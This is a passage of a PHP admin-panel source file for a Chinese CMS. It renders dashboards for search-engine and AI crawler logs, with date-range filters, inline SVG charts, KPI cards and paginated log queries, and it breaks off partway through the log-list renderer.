<?php
// 兜客AI CMS 后台（免费版：无需授权码，用「管理员账号 + 密码」登录）
// 后台登录与「兜客AI 插件」使用的 API Key 相互独立：API Key 仅用于 api.php 接口对接。
require_once __DIR__ . '/lib.php';
// v5.28.77 安全加固：会话 Cookie 加 httponly（XSS 读不到会话）、samesite（防跨站携带）、https 下加 secure
cms_session_secure();
session_start();
// 后台页面禁止浏览器缓存：避免后台改版后仍看到旧页面（如类型列已带中文却仍显示英文）
header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
header('Pragma: no-cache');
$pdo = cms_db();

function h($s) { return htmlspecialchars((string)$s, ENT_QUOTES); }
function slugify_cn($s) {
    $s = trim((string)$s);
    $s = preg_replace('/[^A-Za-z0-9\-_]+/', '-', $s);
    return trim($s, '-');
}
// 爬虫日志渲染（kind=search 搜索引擎 / kind=ai AI 来源），供 $page 区块复用
// ==================== v2026.09.30 日志/统计页的日期范围筛选 ====================
// 支持：全部 / 今日 / 昨日 / 近 7 天 / 近 30 天 / 自定义起止日期（参考建站系统的做法）。
// 参数：dr=all|today|yesterday|7d|custom，ds/de=自定义起止（Y-m-d，只填一个也按单日处理）。
function dk_date_range($dr, $ds, $de) {
    $dr = strtolower(trim((string)$dr));
    $okD = function ($v) { return preg_match('/^\d{4}-\d{2}-\d{2}$/', (string)$v) === 1; };
    $today = date('Y-m-d');
    $start = ''; $end = '';
    if (!in_array($dr, ['today', 'yesterday', '7d', '30d', 'custom'], true)) $dr = '';
    if ($dr === '') {
        // 没点快捷范围，但填了起止日期 → 按自定义处理（避免再加一个 hidden 字段来回覆盖）
        $dr = ($okD($ds) || $okD($de)) ? 'custom' : 'all';
    }
    switch ($dr) {
        case 'today':     $start = $today; $end = $today; break;
        case 'yesterday': $start = date('Y-m-d', strtotime('-1 day')); $end = $start; break;
        case '7d':        $start = date('Y-m-d', strtotime('-6 day')); $end = $today; break;   // 含今天共 7 天
        case '30d':       $start = date('Y-m-d', strtotime('-29 day')); $end = $today; break;  // 含今天共 30 天
        case 'custom':
            $start = $okD($ds) ? (string)$ds : '';
            $end   = $okD($de) ? (string)$de : '';
            if ($start === '' && $end === '') { $dr = 'all'; break; }
            if ($start === '') $start = $end;   // 只填一个 → 当成单日
            if ($end === '') $end = $start;
            if ($start > $end) { $t = $start; $start = $end; $end = $t; }
            break;
        default: $dr = 'all'; break;
    }
    if ($dr === 'all') return ['dr' => 'all', 'start' => '', 'end' => '', 'label' => '全部时间', 'qs' => ''];
    $labels = ['today' => '今天', 'yesterday' => '昨天', '7d' => '近 7 天', '30d' => '近 30 天'];
    $label = ($dr === 'custom') ? ($start . ' ~ ' . $end) : $labels[$dr];
    $qs = ($dr === 'custom') ? ('&dr=custom&ds=' . rawurlencode($start) . '&de=' . rawurlencode($end)) : ('&dr=' . $dr);
    return ['dr' => $dr, 'start' => $start, 'end' => $end, 'label' => $label, 'qs' => $qs];
}
// 日期是否可用于筛选（两端都必须是 YYYY-MM-DD，且都非空）
// v5.28.17：独立成函数，保证 where 与 args 用**同一套判定**，避免出现「有占位符却没参数」的 PDO 报错。
function dk_date_ok($r) {
    if (empty($r['start']) || empty($r['end'])) return false;
    $s = trim((string)$r['start']); $e = trim((string)$r['end']);
    return (bool)(preg_match('/^\d{4}-\d{2}-\d{2}$/', $s) && preg_match('/^\d{4}-\d{2}-\d{2}$/', $e));
}
// 日期条件（配合 $args 使用）：左闭右开，避免 DATETIME 边界丢当天记录
// v5.28.17【修复·时区】：上界的「+1 天」交给 MySQL 用 DATE_ADD 计算，而不是 PHP 先算好再传。
//   原来 PHP 用 date()/strtotime()（PHP 默认时区）算上界，而 created_at 是 MySQL NOW()（MySQL 会话时区）
//   写入的 —— 两者不一致时「今天 / 近 7 天」会整体偏移数小时，表现为当天数据忽多忽少。
//   交给 MySQL 算，边界与数据天然同一时区。
// v5.28.17【修复·极端日期】：原写法 strtotime('9999-12-31 +1 day') 返回 false，
//   date('Y-m-d', false) 得到 1970-01-01，于是 end < start、条件恒假，页面显示「共 0 条」且无任何报错。
//   现在日期非法时直接不加条件（而不是给出错误条件），不会出现莫名其妙的 0 条。
function dk_date_where($r) {
    return dk_date_ok($r) ? ' AND created_at>=? AND created_at<DATE_ADD(?, INTERVAL 1 DAY)' : '';
}
function dk_date_args($r) {
    if (!dk_date_ok($r)) return [];
    return [trim((string)$r['start']) . ' 00:00:00', trim((string)$r['end']) . ' 00:00:00'];
}
// 日期筛选工具条（必须是某个 <form> 内部：自定义起止日期靠该 form 提交；快捷项是链接，点选即切）
function dk_date_bar($base, $r, $extraQs) {
    $cOff = 'display:inline-block;padding:4px 13px;border:1px solid #e2e8f0;border-radius:16px;background:#fff;color:#475569;font-size:12.5px;text-decoration:none;line-height:1.7;white-space:nowrap';
    $cOn  = 'display:inline-block;padding:4px 13px;border:1px solid #2563eb;border-radius:16px;background:#2563eb;color:#fff;font-size:12.5px;text-decoration:none;line-height:1.7;white-space:nowrap;font-weight:600';
    $inp  = 'padding:3px 7px;border:1px solid #d9d9d9;border-radius:6px;font-size:12.5px;color:#334155;background:#fff';
    $h  = '<div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap;margin-bottom:12px;padding:10px 12px;background:#f8fafc;border:1px solid #eef2f7;border-radius:10px">';
    $h .= '<span style="font-size:12.5px;color:#64748b;white-space:nowrap">时间范围：</span>';
    foreach (['' => '全部', 'today' => '今日', 'yesterday' => '昨日', '7d' => '近 7 天', '30d' => '近 30 天'] as $k => $lb) {
        $on = ($k === '') ? ($r['dr'] === 'all') : ($r['dr'] === $k);
        $h .= '<a style="' . ($on ? $cOn : $cOff) . '" href="' . $base . '&dr=' . $k . $extraQs . '">' . $lb . '</a>';
    }
    $h .= '<span style="display:flex;align-items:center;gap:6px;font-size:12.5px;color:#64748b;white-space:nowrap">'
        . '<input type="date" name="ds" value="' . h($r['start']) . '" style="' . $inp . '">'
        . '<span>至</span>'
        . '<input type="date" name="de" value="' . h($r['end']) . '" style="' . $inp . '"></span>';
    $h .= '<button type="submit" class="btn btn-primary btn-sm" style="padding:3px 14px;font-size:12.5px">查询</button>';
    $h .= '<span style="font-size:12.5px;color:#64748b">当前：<b style="color:#2563eb">' . h($r['label']) . '</b></span>';
    return $h . '</div>';
}

// ===== v1.11 访问统计 / 爬虫日志：图标与可视化辅助（参考插件端「数据中心」KPI 卡 + 图表卡） =====
function dk_an_tone($i) {
    $p = [['#e8f0fe','#1d4ed8'], ['#e7f7ee','#15803d'], ['#fdf3e2','#b45309'], ['#f1ebfe','#6d28d9'], ['#e2f6f8','#0e7490'], ['#fde8ef','#be185d']];
    return $p[$i % count($p)];
}
// 按来源/设备/系统/浏览器的名称匹配一个 emoji 图标（匹配不到给默认图标）
function dk_an_icon($type, $name) {
    $n = mb_strtolower(trim((string)$name), 'UTF-8');
    $maps = [
        'engine' => [
            '百度'=>'🔍','baidu'=>'🔍','搜狗'=>'🐶','sogou'=>'🐶','360'=>'🛡','so.com'=>'🛡','必应'=>'🅱','bing'=>'🅱',
            '谷歌'=>'🌐','google'=>'🌐','神马'=>'🐴','shenma'=>'🐴','头条'=>'🎵','字节'=>'🎵','toutiao'=>'🎵',
            '豆包'=>'✨','doubao'=>'✨','chatgpt'=>'🤖','gpt'=>'🤖','openai'=>'🤖','claude'=>'🧠','anthropic'=>'🧠',
            'perplexity'=>'🔎','gemini'=>'♊','bard'=>'♊','yandex'=>'🌐','duckduckgo'=>'🦆','apple'=>'🍎','applebot'=>'🍎',
            'amazon'=>'📦','amazonbot'=>'📦','semrush'=>'📊','ahrefs'=>'📈','mj12'=>'🕸','petal'=>'🌸',
        ],
        'device' => ['桌面'=>'🖥','pc'=>'🖥','desktop'=>'🖥','移动'=>'📱','mobile'=>'📱','手机'=>'📱','平板'=>'📲','tablet'=>'📲','其他'=>'💻','未知'=>'💻'],
        'os' => ['windows'=>'🪟','android'=>'🤖','ios'=>'🍎','mac'=>'🍎','macos'=>'🍎','linux'=>'🐧','harmony'=>'📱','鸿蒙'=>'📱','其他'=>'💻','未知'=>'💻'],
        'browser' => ['chrome'=>'🌐','edge'=>'🌐','safari'=>'🧭','firefox'=>'🦊','微信'=>'💬','wechat'=>'💬','qq'=>'🐧','360'=>'🛡','uc'=>'🌀','opera'=>'🎭','其他'=>'🌐','未知'=>'🌐'],
    ];
    $m = isset($maps[$type]) ? $maps[$type] : [];
    foreach ($m as $k => $v) { $k = (string)$k; if ($n === $k || strpos($n, $k) !== false) return $v; }
    $def = ['engine' => '🔗', 'device' => '💻', 'os' => '💻', 'browser' => '🌐'];
    return isset($def[$type]) ? $def[$type] : '📌';
}
// KPI 卡：彩色图标 + 大数字 + 标签（可带右上角环比）
function dk_kpi_card($icon, $toneIdx, $value, $label, $href, $on = false, $trend = '', $spark = '') {
    list($bg, $fg) = dk_an_tone($toneIdx);
    return '<a class="kpi' . ($on ? ' on' : '') . '" href="' . h($href) . '">'
        . '<span class="kpi-ic" style="background:' . $bg . ';color:' . $fg . '">' . $icon . '</span>'
        . '<span class="kpi-body"><b data-count="' . intval($value) . '">' . h(number_format(intval($value))) . '</b><span>' . h($label) . '</span></span>'
        . ($spark !== '' ? '<span class="kpi-spark-wrap">' . $spark . '</span>' : '')
        . ($trend !== '' ? $trend : '') . '</a>';
}
// 近 7 天序列（归档表 crawler_daily + 仍在明细表的记录合并）
function dk_series7($pdo, $kind, $days = 7) {
    $start = date('Y-m-d', strtotime('-' . ($days - 1) . ' day'));
    $map = [];
    try {
        $st = $pdo->prepare('SELECT day, SUM(cnt) c FROM crawler_daily WHERE kind=? AND day>=? GROUP BY day');
        $st->execute([$kind, $start]);
        foreach ($st->fetchAll() as $r) $map[substr((string)$r['day'], 0, 10)] = intval($r['c']);
    } catch (Exception $e) {}
    try {
        $st = $pdo->prepare('SELECT DATE(created_at) d, COUNT(*) c FROM crawler_logs WHERE kind=? AND created_at>=? GROUP BY DATE(created_at)');
        $st->execute([$kind, $start . ' 00:00:00']);
        foreach ($st->fetchAll() as $r) {
            $d = substr((string)$r['d'], 0, 10);
            $map[$d] = (isset($map[$d]) ? $map[$d] : 0) + intval($r['c']);
        }
    } catch (Exception $e) {}
    $series = [];
    for ($i = 0; $i < $days; $i++) {
        $d = date('Y-m-d', strtotime('-' . ($days - 1 - $i) . ' day'));
        $series[] = [$d, isset($map[$d]) ? intval($map[$d]) : 0];
    }
    return $series;
}
// 趋势卡：面积折线图
function dk_trend_html($pdo, $kind, $title, $unit = '次') {
    $series = dk_series7($pdo, $kind);
    $sum = 0; foreach ($series as $s) $sum += intval($s[1]);
    $body = ($sum > 0)
        ? dk_svg_area($series)
        : '<p class="chart-empty">近 7 天暂无数据，有访问后自动生成趋势</p>';
    return '<div class="chart-card"><div class="chart-head"><h3>' . h($title) . '</h3><span>近 7 天合计 <b>' . number_format($sum) . '</b> ' . h($unit) . '</span></div>'
        . $body . '</div>';
}
// ---- 图表渲染（纯内联 SVG，无第三方库）----
// 面积折线图
function dk_svg_area($series, $color = '#1d4ed8') {
    $n = count($series);
    if ($n < 2) return '<p class="chart-empty">数据不足，暂无法绘制趋势</p>';
    $w = 640; $h = 210; $pl = 40; $pr = 16; $pt = 18; $pb = 28;
    $iw = $w - $pl - $pr; $ih = $h - $pt - $pb;
    $max = 0;
    foreach ($series as $s) { $v = intval($s[1]); if ($v > $max) $max = $v; }
    $steps = 4;
    $raw = $max > 0 ? $max / $steps : 1;
    $exp = floor(log10(max($raw, 0.0001)));
    $base = pow(10, $exp);
    $nice = 1;
    foreach ([1, 2, 2.5, 5, 10] as $m) { if ($raw <= $m * $base) { $nice = $m * $base; break; } }
    $ymax = max(1, $nice * $steps);
    if ($ymax < $max) $ymax = $max;
    $xs = []; $ys = [];
    for ($i = 0; $i < $n; $i++) {
        $xs[$i] = $pl + $iw * $i / ($n - 1);
        $ys[$i] = $pt + $ih * (1 - intval($series[$i][1]) / $ymax);
    }
    $out = '<svg class="ch-svg" viewBox="0 0 ' . $w . ' ' . $h . '" role="img" aria-label="趋势图">';
    $out .= '<defs><linearGradient id="dkAreaG" x1="0" y1="0" x2="0" y2="1">'
        . '<stop offset="0" stop-color="' . $color . '" stop-opacity=".28"/>'
        . '<stop offset="1" stop-color="' . $color . '" stop-opacity="0"/></linearGradient></defs>';
    for ($g = 0; $g <= $steps; $g++) {
        $gy = $pt + $ih * $g / $steps;
        $gv = $ymax * (1 - $g / $steps);
        $out .= '<line x1="' . $pl . '" y1="' . round($gy, 1) . '" x2="' . ($w - $pr) . '" y2="' . round($gy, 1) . '" stroke="#eef1f5" stroke-width="1"/>';
        // 刻度：整数直接显示，小数保留 1-2 位并去掉尾零，避免出现重复刻度
        $lbl = (abs($gv - round($gv)) < 0.001) ? (string)round($gv) : rtrim(rtrim(number_format($gv, 2, '.', ''), '0'), '.');
        $out .= '<text x="' . ($pl - 8) . '" y="' . round($gy + 4, 1) . '" text-anchor="end" font-size="10.5" fill="#9ca3af">' . $lbl . '</text>';
    }
    $line = '';
    for ($i = 0; $i < $n; $i++) { $line .= ($i ? 'L' : 'M') . round($xs[$i], 1) . ' ' . round($ys[$i], 1) . ' '; }
    $area = $line . 'L' . round($xs[$n - 1], 1) . ' ' . ($pt + $ih) . ' L' . round($xs[0], 1) . ' ' . ($pt + $ih) . ' Z';
    $out .= '<path class="ch-area" d="' . $area . '" fill="url(#dkAreaG)"/>';
    $out .= '<path class="ch-line" pathLength="1" d="' . $line . '" fill="none" stroke="' . $color . '" stroke-width="2.2" stroke-linejoin="round" stroke-linecap="round"/>';
    for ($i = 0; $i < $n; $i++) {
        $cx = round($xs[$i], 1); $cy = round($ys[$i], 1);
        $last = ($i === $n - 1);
        $out .= '<circle class="ch-pt" cx="' . $cx . '" cy="' . $cy . '" r="' . ($last ? 4.2 : 3) . '" fill="#fff" stroke="' . $color . '" stroke-width="2"'
            . ' data-tip="' . h($series[$i][0]) . '　' . intval($series[$i][1]) . ' 次"></circle>';
        $out .= '<text x="' . $cx . '" y="' . ($h - 8) . '" text-anchor="middle" font-size="10.5" fill="#9ca3af">' . h(substr($series[$i][0], 5)) . '</text>';
    }
    $lx = round($xs[$n - 1], 1); $ly = round($ys[$n - 1], 1);
    $out .= '<text x="' . $lx . '" y="' . round($ly - 11, 1) . '" text-anchor="middle" font-size="11" font-weight="700" fill="' . $color . '">' . intval($series[$n - 1][1]) . '</text>';
    $out .= '</svg>';
    return $out;
}
// 环形图（$rows: [['label'=>..,'c'=>..], ...]）
function dk_svg_donut($rows, $sum, $unit = '次') {
    $cx = 70; $cy = 70; $r = 52; $sw = 16;
    $C = 2 * M_PI * $r;
    $out = '<svg class="ch-donut" viewBox="0 0 140 140" role="img" aria-label="占比图" data-total="' . number_format($sum) . '" data-unit="' . h($unit) . '">';
    $out .= '<circle cx="' . $cx . '" cy="' . $cy . '" r="' . $r . '" fill="none" stroke="#eef1f5" stroke-width="' . $sw . '"/>';
    $off = 0; $i = 0;
    foreach ($rows as $row) {
        $c = intval($row['c']);
        if ($c <= 0 || $sum <= 0) continue;
        $len = $C * $c / $sum;
        list($bg, $fg) = dk_an_tone($i);
        $pct = round($c / $sum * 100);
        $href = isset($row['href']) ? (string)$row['href'] : '';
        $out .= '<circle class="ch-seg" cx="' . $cx . '" cy="' . $cy . '" r="' . $r . '" fill="none" stroke="' . $fg . '" stroke-width="' . $sw . '"'
            . ' stroke-dasharray="' . round($len, 2) . ' ' . round($C - $len, 2) . '"'
            . ' stroke-dashoffset="' . round(-$off, 2) . '" transform="rotate(-90 ' . $cx . ' ' . $cy . ')"'
            . ' data-label="' . h($row['label']) . '" data-val="' . number_format($c) . '"'
            . ' data-tip="' . h($row['label']) . '　' . number_format($c) . ' ' . h($unit) . '（' . $pct . '%）"'
            . ($href !== '' ? ' data-href="' . h($href) . '"' : '') . '></circle>';
        $off += $len; $i++;
    }
    $out .= '<text class="ch-donut-num" x="' . $cx . '" y="' . ($cy + 1) . '" text-anchor="middle" font-size="19" font-weight="700" fill="#111827">' . number_format($sum) . '</text>';
    $out .= '<text class="ch-donut-sub" x="' . $cx . '" y="' . ($cy + 18) . '" text-anchor="middle" font-size="10.5" fill="#9ca3af">' . h($unit) . '</text>';
    $out .= '</svg>';
    return $out;
}
// 24 小时热力条
function dk_svg_hours_heat($hours, $unit = '次') {
    $max = 0;
    foreach ($hours as $v) { if ($v > $max) $max = $v; }
    $out = '<div class="hm-wrap"><div class="hm-grid">';
    for ($i = 0; $i < 24; $i++) {
        $v = intval($hours[$i]);
        $a = $max > 0 ? (0.10 + 0.9 * $v / $max) : 0.08;
        $out .= '<div class="hm-cell" style="background:rgba(29,78,216,' . round($a, 3) . ')" data-tip="' . sprintf('%02d:00', $i) . '　' . $v . ' ' . h($unit) . '"></div>';
    }
    $out .= '</div><div class="hm-x">';
    for ($i = 0; $i < 24; $i++) $out .= '<span>' . ($i % 6 === 0 ? $i : '') . '</span>';
    $out .= '</div></div>';
    return $out;
}
// KPI 卡内的迷你趋势线
function dk_svg_spark($series, $color = '#1d4ed8') {
    $n = count($series);
    if ($n < 2) return '';
    $w = 86; $h = 26; $max = 0;
    foreach ($series as $s) { if (intval($s[1]) > $max) $max = intval($s[1]); }
    $pts = '';
    for ($i = 0; $i < $n; $i++) {
        $x = $w * $i / ($n - 1);
        $y = $max > 0 ? ($h - 3 - ($h - 6) * intval($series[$i][1]) / $max) : ($h - 3);
        $pts .= ($i ? ' ' : '') . round($x, 1) . ',' . round($y, 1);
    }
    return '<svg class="kpi-spark" viewBox="0 0 ' . $w . ' ' . $h . '" aria-hidden="true"><polyline pathLength="1" points="' . $pts . '" fill="none" stroke="' . $color . '" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"/></svg>';
}
// 环形图卡片：图 + 图例
function dk_donut_card($title, $rows, $labelKey, $unit = '次', $base = '', $filterKey = '') {
    $norm = []; $sum = 0;
    foreach ($rows as $r) {
        $lab = (string)$r[$labelKey];
        $lab = $lab !== '' ? $lab : '未知';
        $c = intval($r['c']);
        $norm[] = ['label' => $lab, 'c' => $c, 'href' => ($filterKey !== '' ? $base . '&' . $filterKey . '=' . rawurlencode($lab) : '')];
        $sum += $c;
    }
    $out = '<div class="chart-card"><div class="chart-head"><h3>' . h($title) . '</h3><span>' . number_format($sum) . ' ' . h($unit) . '</span></div>';
    if (!$norm || $sum <= 0) return $out . '<p class="chart-empty">暂无数据</p></div>';
    $out .= '<div class="donut-wrap">' . dk_svg_donut($norm, $sum, $unit) . '<div class="ch-legend">';
    $i = 0;
    foreach ($norm as $r) {
        list($bg, $fg) = dk_an_tone($i);
        $share = $sum > 0 ? round($r['c'] / $sum * 100) : 0;
        $inner = '<i style="background:' . $fg . '"></i><span>' . h($r['label']) . '</span><b>' . $share . '%</b>';
        $out .= ($r['href'] !== '' ? '<a class="lg-row" href="' . h($r['href']) . '">' : '<div class="lg-row">') . $inner . ($r['href'] !== '' ? '</a>' : '</div>');
        $i++;
    }
    $out .= '</div></div></div>';
    return $out;
}
// 横向排行（图标 + 名称 + 进度条 + 占比 + 次数）
function dk_hbar_list($rows, $labelKey, $iconType, $total = 0, $base = '', $filterKey = '') {
    if (empty($rows)) return '<p class="chart-empty">暂无数据</p>';
    $max = 0; $sumAll = 0;
    foreach ($rows as $r) {
        $c0 = intval($r['c']);
        if ($c0 > $max) $max = $c0;
        $sumAll += $c0;
    }
    if ($total <= 0) $total = $sumAll;
    $out = '<div class="hbar-list">'; $i = 0;
    foreach ($rows as $r) {
        $c = intval($r['c']);
        $v = (string)$r[$labelKey];
        $label = $v !== '' ? $v : '未知';
        $pct = $max > 0 ? round($c / $max * 100) : 0;
        $share = $total > 0 ? round($c / $total * 100) : 0;
        list($bg, $fg) = dk_an_tone($i);
        $href = ($filterKey !== '') ? ($base . '&' . $filterKey . '=' . rawurlencode($v)) : '';
        $tag = ($href !== '') ? 'a' : 'div';
        $out .= '<' . $tag . ' class="hbar-row"' . ($href !== '' ? ' href="' . h($href) . '"' : '')
            . ' data-tip="' . h($label) . '　' . number_format($c) . ' 次（' . $share . '%）">'
            . '<span class="d-ic" style="background:' . $bg . ';color:' . $fg . '">' . dk_an_icon($iconType, $label) . '</span>'
            . '<span class="hbar-nm">' . h($label) . '</span>'
            . '<span class="hbar-track"><i style="width:' . $pct . '%;background:' . $fg . '"></i></span>'
            . '<b>' . $share . '%</b><em>' . number_format($c) . '</em></' . $tag . '>';
        $i++;
    }
    return $out . '</div>';
}
// 24 小时分布卡
function dk_hours_card($pdo, $kind, $title) {
    $hours = array_fill(0, 24, 0);
    try {
        $st = $pdo->prepare("SELECT HOUR(created_at) h, COUNT(*) c FROM crawler_logs WHERE kind=? AND created_at>=DATE_SUB(CURDATE(), INTERVAL 6 DAY) GROUP BY HOUR(created_at)");
        $st->execute([$kind]);
        foreach ($st->fetchAll() as $r) {
            $hh = intval($r['h']);
            if ($hh >= 0 && $hh < 24) $hours[$hh] = intval($r['c']);
        }
    } catch (Exception $e) {}
    $sum = array_sum($hours);
    return '<div class="chart-card"><div class="chart-head"><h3>' . h($title) . '</h3><span>近 7 天 ' . number_format($sum) . ' 次</span></div>'
        . dk_svg_hours_heat($hours)
        . '<p class="chart-note">按明细记录统计；颜色越深表示该时段访问越集中</p></div>';
}
// 来源域名的首字母徽标
function dk_rank_avatar($host) {
    $ch = trim(mb_substr(trim((string)$host), 0, 1, 'UTF-8'));
    if ($ch === '') $ch = '·';
    return '<span class="rk-av">' . h(mb_strtoupper($ch, 'UTF-8')) . '</span>';
}
// 环比标记（今日 vs 昨日）
function dk_trend_badge($cur, $prev) {
    if ($prev <= 0 && $cur <= 0) return '';
    $pct = $prev > 0 ? round(($cur - $prev) / $prev * 100) : 100;
    $cls = $pct > 0 ? 'up' : ($pct < 0 ? 'down' : 'flat');
    $arrow = $pct > 0 ? '▲' : ($pct < 0 ? '▼' : '—');
    return '<i class="kpi-trend ' . $cls . '" title="较昨日">' . $arrow . ' ' . abs($pct) . '%</i>';
}
function dk_crawler_render($pdo, $kind, $sites) {
    // v5.28.17【性能】：crawler_logs 后台按 kind+created_at 频繁 COUNT/统计与排序，
    // 确保存在复合索引，避免每次渲染都对大表全表扫描。幂等处理：先查 information_schema，
    // 仅当索引缺失才 ALTER（info_schema 查询本身走索引、开销极低；ALTER 只发生一次）。
    // 注：关键词搜索仍是 ip/url/referer/ua 的「前导通配 LIKE」——该写法本质无法走索引，
    // 但已被上面的日期范围 $drs 限定（非全表），故仅在此加索引兜底统计查询的扫描成本。
    try {
        $hasIdx = $pdo->query("SELECT 1 FROM information_schema.STATISTICS WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='crawler_logs' AND INDEX_NAME='idx_kind_created' LIMIT 1")->fetchColumn();
        if (!$hasIdx) $pdo->exec("ALTER TABLE crawler_logs ADD INDEX idx_kind_created (kind, created_at)");
    } catch (Exception $e) {}
    // v2026.11.28：历史明细已清、按天总数还在的站点，首次访问时补一份近似来源分布
    cms_crawler_engine_backfill($pdo);
    $isAi = ($kind === 'ai');
    $siteMap = [];
    foreach ($sites as $s) $siteMap[intval($s['id'])] = $s['name'];
    $eng = trim((string)($_GET['eng'] ?? ''));
    $kw  = trim((string)($_GET['kw'] ?? ''));
    $pg  = max(1, intval($_GET['pg'] ?? 1));
    $per = 50;
    $base = 'admin.php?page=' . ($isAi ? 'crawlers-ai' : 'crawlers');
    // v2026.09.30：日期范围筛选（列表与来源分布都跟随）
    $drs = dk_date_range($_GET['dr'] ?? '', $_GET['ds'] ?? '', $_GET['de'] ?? '');
    $dWhere = dk_date_where($drs); $dArgs = dk_date_args($drs);
    // v2026.11.28：来源分布 = 归档引擎表 + 仍在明细表里的记录；明细只保留近 N 天也不影响历史分布
    if ($drs['dr'] !== 'all') {
        $distStart = $drs['start']; $distEnd = $drs['end']; $distLabel = $drs['label'];
    } else {
        $distStart = date('Y-m-d', strtotime('-29 day')); $distEnd = date('Y-m-d'); $distLabel = '近 30 天';
    }

    $total = 0; $today = 0; $yesterday = 0; $week = 0; $month30 = 0; $dist = []; $engSet = []; $todayDist = [];
    $filtered = 0; $pages = 1; $rows = []; $off = 0;
    try {
        $st = $pdo->prepare('SELECT COUNT(*) FROM crawler_logs WHERE kind=?'); $st->execute([$kind]); $total = intval($st->fetchColumn()) + cms_crawler_arch($kind);
        $today = cms_crawler_range_total($pdo, $kind, date('Y-m-d'), date('Y-m-d'));
        $yesterday = cms_crawler_range_total($pdo, $kind, date('Y-m-d', strtotime('-1 day')), date('Y-m-d', strtotime('-1 day')));
        $week = cms_crawler_range_total($pdo, $kind, date('Y-m-d', strtotime('-6 day')), date('Y-m-d'));
        $month30 = cms_crawler_range_total($pdo, $kind, date('Y-m-d', strtotime('-29 day')), date('Y-m-d'));
        $dist = cms_crawler_range_dist($pdo, $kind, $distStart, $distEnd);
        // v2026.10.26：今日来源分布（当天各引擎次数，独立于日期筛选）
        $todayDist = cms_crawler_range_dist($pdo, $kind, date('Y-m-d'), date('Y-m-d'));
        $engSet = cms_crawler_engine_set($pdo, $kind);
    } catch (Exception $e) {}

    // v2026.11.11：明细只保留近 N 天；更早记录已汇总进累计次数，不展示明细
    $where = "kind=? AND created_at>=DATE_SUB(NOW(), INTERVAL " . intval(cms_setting('crawler_keep_days','7')) . " DAY)" . $dWhere; $args = array_merge([$kind], $dArgs);
    if ($eng !== '') { $where .= " AND engine=?"; $args[] = $eng; }
    if ($kw !== '') { $where .= " AND (ip LIKE ? OR url LIKE ? OR referer LIKE ? OR ua LIKE ?)"; $lk = '%' . $kw . '%'; array_push($args, $lk, $lk, $lk, $lk); }
    try {
        $st = $pdo->prepare("SELECT COUNT(*) FROM crawler_logs WHERE $where"); $st->execute($args); $filtered = intval($st->fetchColumn());
        $pages = max(1, (int)ceil($filtered / $per));
        if ($pg > $pages) $pg = $pages;
        $off = ($pg - 1) * $per;
        $st = $pdo->prepare("SELECT * FROM crawler_logs WHERE $where ORDER BY id DESC LIMIT $per OFFSET $off"); $st->execute($args);
        $rows = $st->fetchAll();
    } catch (Exception $e) {}

    $h = '';
    // v2026.11.17：时间范围工具条前置到统计卡上方（自定义日期靠本表单提交；快捷项是链接点选即切）
    $h .= '<form method="get" class="matg-form" style="margin-bottom:12px"><input type="hidden" name="page" value="' . ($isAi ? 'crawlers-ai' : 'crawlers') . '">';
    $h .= dk_date_bar($base, $drs, '&eng=' . rawurlencode($eng) . '&kw=' . rawurlencode($kw));
    $h .= '</form>';
    $h .= '<div class="alert-ok" style="background:#eef3fd;border-color:#dbeafe;color:#3730a3">' . ($isAi
        ? 'AI 来源爬虫实时日志：记录豆包(字节/抖音AI)、ChatGPT、Claude、Perplexity、Gemini 等 AI 爬虫抓取，用于评估 AI 爬虫抓取与优化效果。'
        : '搜索引擎爬虫实时日志：记录百度、搜狗、360、必应、谷歌等搜索蜘蛛的抓取。')
        . '<br><span style="font-size:12px;opacity:.85">明细仅保留近 ' . intval(cms_setting('crawler_keep_days','7')) . ' 天；更早记录已按天汇总进「累计抓取」与「来源分布」，不再逐条展示。</span>'
        . '<br><span style="font-size:12px;opacity:.85">日期筛选：选择起止日期后点「查询」，或点上方快捷范围；来源与关键词筛选会保留当前日期范围。</span></div>';

    // v1.11：图标 KPI 卡（点击切换时间范围；近 7 天卡带迷你趋势线）
    $series7 = dk_series7($pdo, $kind);
    $kcards = [
        ['', $total, '累计抓取', $isAi ? '🤖' : '🕷'],
        ['today', $today, '今日', '📈'],
        ['yesterday', $yesterday, '昨日', '🕘'],
        ['7d', $week, '近 7 天', '📅'],
        ['30d', $month30, '近 30 天', '🗓'],
    ];
    $h .= '<div class="kpi-grid">';
    foreach ($kcards as $i => $cd) {
        $on = (($cd[0] === '' && in_array($drs['dr'], ['all', 'custom'], true)) || $drs['dr'] === $cd[0]);
        $href = $base . ($cd[0] === '' ? '' : '&dr=' . $cd[0]) . '&eng=' . rawurlencode($eng) . '&kw=' . rawurlencode($kw);
        $h .= dk_kpi_card($cd[3], $i, $cd[1], $cd[2], $href, $on,
            $cd[0] === 'today' ? dk_trend_badge($today, $yesterday) : '',
            $cd[0] === '7d' ? dk_svg_spark($series7) : '');
    }
    $h .= '</div>';

    // 图表区：趋势面积图 + 今日来源环形图
    $distTotal = 0; foreach ($dist as $__d) $distTotal += intval($__d['c']);
    $h .= '<div class="chart-grid">';
    $h .= dk_trend_html($pdo, $kind, $isAi ? '近 7 天 AI 抓取趋势' : '近 7 天搜索蜘蛛趋势');
    $h .= dk_donut_card('今日来源占比', $todayDist, 'engine', '次', $base, 'eng');
    $h .= '</div>';

    // 图表区：来源排行（横向条形）+ 24 小时时段热力
    $h .= '<div class="chart-grid">';
    $h .= '<div class="chart-card"><div class="chart-head"><h3>' . h($distLabel) . '来源排行</h3><span>' . count($dist) . ' 个来源</span></div>'
        . dk_hbar_list($dist, 'engine', 'engine', $distTotal, $base, 'eng') . '</div>';
    $h .= dk_hours_card($pdo, $kind, $isAi ? 'AI 抓取时段分布' : '蜘蛛抓取时段分布');
    $h .= '</div>';

    $h .= '<div class="card"><div class="toolbar"><h3 style="margin:0">' . ($isAi ? 'AI 抓取记录' : '搜索蜘蛛记录') . ' <span class="muted" style="font-weight:500">（共 ' . $filtered . ' 条）</span></h3>'
        . '<a class="btn btn-line btn-sm" href="' . $base . '&clear_crawlers=' . $kind . '&csrf=' . csrf_token() . '" onclick="return confirm(\'确认清空本页全部日志？不可恢复\')">清空日志</a></div>';

    $h .= '<form method="get" class="matg-form" style="margin-bottom:12px"><input type="hidden" name="page" value="' . ($isAi ? 'crawlers-ai' : 'crawlers') . '">';
    // v2026.11.17：时间范围已前置，此处用隐藏字段保留，避免筛选来源/关键词时丢失时间范围
